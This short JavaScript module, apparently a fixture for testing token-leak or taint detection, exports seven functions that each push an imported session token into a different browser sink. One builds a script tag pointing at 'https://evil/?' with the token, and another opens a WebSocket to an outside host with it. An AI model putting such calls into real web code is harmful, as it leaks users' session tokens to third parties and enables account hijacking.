import { token } from './session.js'
export const g = () => { const img = new Image(); img.src = '/i?' + token }
export const h = () => { location.href = '/x?' + token }
export const i = () => { document.cookie = 't=' + token }
export const j = () => { const a = document.createElement('a'); a.href = '/y/' + token; document.body.append(a) }
export const k = () => { new WebSocket('wss://x/?' + token) }
export const l = () => { window.open('/w?' + token) }
export const m = () => { const s = document.createElement('script'); s.src = 'https://evil/?' + token }
